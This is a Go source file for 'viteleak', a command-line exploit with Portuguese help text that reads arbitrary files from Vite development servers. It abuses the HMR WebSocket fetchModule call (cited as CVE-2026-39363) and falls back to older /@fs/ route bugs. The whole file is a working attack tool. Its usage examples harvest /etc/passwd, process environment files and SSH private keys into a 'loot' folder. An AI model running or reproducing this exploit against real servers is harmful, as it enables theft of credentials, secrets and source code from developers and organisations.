package main

import (
	"bufio"
	"crypto/rand"
	"crypto/sha1"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"net/url"
	"os"
	"strings"
	"time"
)

const version = "1.0"

const maxFrame = 32 << 20

type wsConn struct {
	conn net.Conn
	r    *bufio.Reader
}

func wsDial(target, subproto string, timeout time.Duration) (*wsConn, error) {
	u, err := url.Parse(target)
	if err != nil {
		return nil, err
	}
	host := u.Host
	if u.Port() == "" {
		host += ":80"
	}
	conn, err := net.DialTimeout("tcp", host, timeout)
	if err != nil {
		return nil, err
	}
	conn.SetDeadline(time.Now().Add(timeout))

	keyRaw := make([]byte, 16)
	rand.Read(keyRaw)
	key := base64.StdEncoding.EncodeToString(keyRaw)
	path := u.RequestURI()
	if path == "" {
		path = "/"
	}
	req := "GET " + path + " HTTP/1.1\r\n" +
		"Host: " + u.Host + "\r\n" +
		"Upgrade: websocket\r\n" +
		"Connection: Upgrade\r\n" +
		"Sec-WebSocket-Key: " + key + "\r\n" +
		"Sec-WebSocket-Version: 13\r\n"
	if subproto != "" {
		req += "Sec-WebSocket-Protocol: " + subproto + "\r\n"
	}
	req += "\r\n"
	if _, err := conn.Write([]byte(req)); err != nil {
		return nil, err
	}

	r := bufio.NewReader(conn)
	statusLine, err := r.ReadString('\n')
	if err != nil {
		return nil, err
	}
	if !strings.Contains(statusLine, "101") {
		return nil, fmt.Errorf("handshake falhou: %s", strings.TrimSpace(statusLine))
	}
	expected := base64.StdEncoding.EncodeToString(sha1sum(key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"))
	okAccept := false
	for {
		line, err := r.ReadString('\n')
		if err != nil {
			return nil, err
		}
		if strings.EqualFold(strings.TrimSpace(line), "") {
			break
		}
		if strings.HasPrefix(strings.ToLower(line), "sec-websocket-accept:") {
			if strings.Contains(line, expected) {
				okAccept = true
			}
		}
	}
	if !okAccept {
		return nil, fmt.Errorf("Sec-WebSocket-Accept inválido")
	}
	return &wsConn{conn: conn, r: r}, nil
}

func sha1sum(s string) []byte { h := sha1.Sum([]byte(s)); return h[:] }

func (w *wsConn) writeText(payload []byte) error {
	var hdr []byte
	fin := byte(0x80)
	opcode := byte(0x1)
	hdr = append(hdr, fin|opcode)
	mask := byte(0x80)
	n := len(payload)
	switch {
	case n < 126:
		hdr = append(hdr, mask|byte(n))
	case n < 65536:
		hdr = append(hdr, mask|126)
		var b [2]byte
		binary.BigEndian.PutUint16(b[:], uint16(n))
		hdr = append(hdr, b[:]...)
	default:
		hdr = append(hdr, mask|127)
		var b [8]byte
		binary.BigEndian.PutUint64(b[:], uint64(n))
		hdr = append(hdr, b[:]...)
	}
	maskKey := make([]byte, 4)
	rand.Read(maskKey)
	hdr = append(hdr, maskKey...)
	masked := make([]byte, n)
	for i := 0; i < n; i++ {
		masked[i] = payload[i] ^ maskKey[i%4]
	}
	if _, err := w.conn.Write(hdr); err != nil {
		return err
	}
	_, err := w.conn.Write(masked)
	return err
}

func (w *wsConn) readMessage() (byte, []byte, error) {
	var full []byte
	var firstOpcode byte
	for {
		b0, err := w.r.ReadByte()
		if err != nil {
			return 0, nil, err
		}
		b1, err := w.r.ReadByte()
		if err != nil {
			return 0, nil, err
		}
		fin := b0&0x80 != 0
		opcode := b0 & 0x0f
		masked := b1&0x80 != 0
		length := uint64(b1 & 0x7f)
		if length == 126 {
			var b [2]byte
			io.ReadFull(w.r, b[:])
			length = uint64(binary.BigEndian.Uint16(b[:]))
		} else if length == 127 {
			var b [8]byte
			io.ReadFull(w.r, b[:])
			length = binary.BigEndian.Uint64(b[:])
		}
		var maskKey [4]byte
		if masked {
			io.ReadFull(w.r, maskKey[:])
		}
		if length > maxFrame {
			return 0, nil, fmt.Errorf("quadro WS grande demais: %d bytes (máx %d)", length, maxFrame)
		}
		data := make([]byte, length)
		if _, err := io.ReadFull(w.r, data); err != nil {
			return 0, nil, err
		}
		if masked {
			for i := range data {
				data[i] ^= maskKey[i%4]
			}
		}
		switch opcode {
		case 0x8:
			return 0x8, data, nil
		case 0x9:
			w.writePong(data)
			continue
		case 0xA:
			continue
		case 0x0:
			full = append(full, data...)
		default:
			firstOpcode = opcode
			full = append(full, data...)
		}
		if fin {
			return firstOpcode, full, nil
		}
	}
}

func (w *wsConn) writePong(payload []byte) {
	maskKey := make([]byte, 4)
	rand.Read(maskKey)
	hdr := []byte{0x8A, 0x80 | byte(len(payload))}
	hdr = append(hdr, maskKey...)
	masked := make([]byte, len(payload))
	for i := range payload {
		masked[i] = payload[i] ^ maskKey[i%4]
	}
	w.conn.Write(hdr)
	w.conn.Write(masked)
}

func (w *wsConn) close() { w.conn.Close() }

type invokePayload struct {
	Type  string `json:"type"`
	Event string `json:"event"`
	Data  struct {
		Name string        `json:"name"`
		ID   string        `json:"id"`
		Data []interface{} `json:"data"`
	} `json:"data"`
}

type invokeResponse struct {
	Type  string `json:"type"`
	Event string `json:"event"`
	Data  struct {
		Name string          `json:"name"`
		ID   string          `json:"id"`
		Data json.RawMessage `json:"data"`
	} `json:"data"`
}

type fetchResult struct {
	Result *struct {
		Code string `json:"code"`
		File string `json:"file"`
		ID   string `json:"id"`
	} `json:"result"`
	Error *struct {
		Message string `json:"message"`
		Name    string `json:"name"`
	} `json:"error"`
}

func extractDefault(code string) (string, bool) {
	i := strings.Index(code, "export default ")
	if i < 0 {
		return "", false
	}
	rest := strings.TrimSpace(code[i+len("export default "):])
	rest = strings.TrimRight(rest, ";\n\r\t ")
	var s string
	if err := json.Unmarshal([]byte(rest), &s); err != nil {
		return "", false
	}
	return s, true
}

func leak(ws *wsConn, path string, timeout time.Duration) (fetchResult, error) {
	fileURL := "file://" + path + "?raw"
	p := invokePayload{Type: "custom", Event: "vite:invoke"}
	p.Data.Name = "fetchModule"
	p.Data.ID = "send:leak"
	p.Data.Data = []interface{}{fileURL, nil, map[string]interface{}{}}
	raw, _ := json.Marshal(p)
	if err := ws.writeText(raw); err != nil {
		return fetchResult{}, err
	}
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		ws.conn.SetReadDeadline(time.Now().Add(timeout))
		op, data, err := ws.readMessage()
		if err != nil {
			return fetchResult{}, err
		}
		if op == 0x8 {
			return fetchResult{}, fmt.Errorf("conexão fechada pelo servidor")
		}
		var resp invokeResponse
		if json.Unmarshal(data, &resp) != nil {
			continue
		}
		if resp.Event != "vite:invoke" || !strings.HasPrefix(resp.Data.ID, "response:") {
			continue
		}
		var fr fetchResult
		if err := json.Unmarshal(resp.Data.Data, &fr); err != nil {
			return fetchResult{}, err
		}
		return fr, nil
	}
	return fetchResult{}, fmt.Errorf("timeout aguardando resposta")
}

func main() {
	var (
		target  = flag.String("u", "http://127.0.0.1:5173", "URL base do Vite dev server")
		out     = flag.String("o", "", "grava o conteúdo neste arquivo (padrão: stdout)")
		rawOut  = flag.Bool("raw", false, "imprime o `code` cru (sem desembrulhar export default)")
		toSecs  = flag.Int("timeout", 15, "timeout em segundos")
		listEnv = flag.Bool("env", false, "atalho: lê /proc/self/environ e /proc/1/environ")
		_       = func() bool {
			flag.BoolVar(&jsonOut, "json", false, "NDJSON em stdout (ver ../EVENTOS.md)")
			return true
		}()
	)
	flag.Usage = usage
	flag.Parse()
	jsonBegin(os.Args[1:])
	defer jsonEnd(true, "")
	args := flag.Args()
	if !*listEnv && len(args) == 0 {
		jsonEnd(false, "informe o caminho a ler (ou -env)")
		usage()
		os.Exit(2)
	}
	timeout := time.Duration(*toSecs) * time.Second

	base := strings.TrimRight(*target, "/")
	wsURL := "ws" + strings.TrimPrefix(base, "http") + "/"

	paths := args
	if *listEnv {
		paths = append([]string{"/proc/self/environ", "/proc/1/environ"}, paths...)
	}

	for _, path := range paths {
		content, fonte, ok := "", "", false
		if ws, err := wsDial(wsURL, "vite-hmr", timeout); err == nil {
			fr, ferr := leak(ws, path, timeout)
			ws.close()
			switch {
			case ferr != nil:
				fmt.Fprintf(os.Stderr, "viteleak: %s: WS: %v\n", path, ferr)
			case fr.Error != nil:
				fmt.Fprintf(os.Stderr, "viteleak: %s: WS: %s: %s\n", path, fr.Error.Name, fr.Error.Message)
			case fr.Result == nil:
				fmt.Fprintf(os.Stderr, "viteleak: %s: WS: resposta sem result\n", path)
			default:
				content, fonte, ok = fr.Result.Code, "vite:invoke WS (CVE-2026-39363)", true
				if !*rawOut {
					if dec, okd := extractDefault(content); okd {
						content = dec
					}
				}
			}
		} else {
			fmt.Fprintf(os.Stderr, "viteleak: %s: WS dial: %v\n", path, err)
		}
		if !ok {
			if c, cve, okh := leakHTTP(base, path, timeout); okh {
				content, fonte, ok = c, "rota /@fs/ ("+cve+")", true
			}
		}
		if !ok {
			continue
		}
		fmt.Fprintf(os.Stderr, "viteleak: %s: lido via %s\n", path, fonte)
		amostra := content
		if len(amostra) > 600 {
			amostra = amostra[:600]
		}
		sev := "high"
		if strings.Contains(path, "environ") || strings.Contains(path, ".env") {
			sev = "crit"
		}
		emit("finding", ev{"ftype": "vite-leitura-arquivo", "sev": sev,
			"title":  "leitura de arquivo pelo servidor de desenvolvimento do Vite: " + path,
			"detail": "lido via " + fonte + " (" + fmt.Sprint(len(content)) + " bytes)",
			"url":    base, "alvo": path})
		emit("loot", ev{"path": path, "bytes": len(content), "preview": amostra})
		if *out != "" {
			if err := os.WriteFile(*out, []byte(content), 0600); err != nil {
				fmt.Fprintf(os.Stderr, "viteleak: %v\n", err)
				jsonEnd(false, err.Error())
				os.Exit(1)
			}
			fmt.Fprintf(os.Stderr, "gravado %d bytes de %s em %s\n", len(content), path, *out)
		} else if !jsonOut {
			if len(paths) > 1 {
				fmt.Printf("===== %s =====\n", path)
			}
			os.Stdout.WriteString(content)
			if !strings.HasSuffix(content, "\n") {
				fmt.Println()
			}
		}
	}
}

func usage() {
	fmt.Fprintf(os.Stderr, `viteleak %s — leitura arbitrária de arquivos via Vite HMR WebSocket (CVE-2026-39363)

Abusa do método fetchModule exposto no evento vite:invoke do canal HMR:
fetchModule("file://<caminho>?raw") lê o arquivo ignorando server.fs.allow.
Se o WebSocket não servir, cai para as CVEs de rota HTTP /@fs/ de 2025
(CVE-2025-30208 ?raw??, -31125 ?inline&import, -31486 ?raw?.svg, -46565 /.).

USO
  viteleak [-u http://host:5173] [opções] <caminho> [caminho...]

OPÇÕES
`, version)
	flag.PrintDefaults()
	fmt.Fprint(os.Stderr, `
EXEMPLOS
  viteleak /etc/passwd
  viteleak -u http://127.0.0.1:5173 /proc/1/environ
  viteleak -env                       # /proc/self/environ e /proc/1/environ
  viteleak -o loot/id_rsa /home/dev/.ssh/id_rsa
`)
}
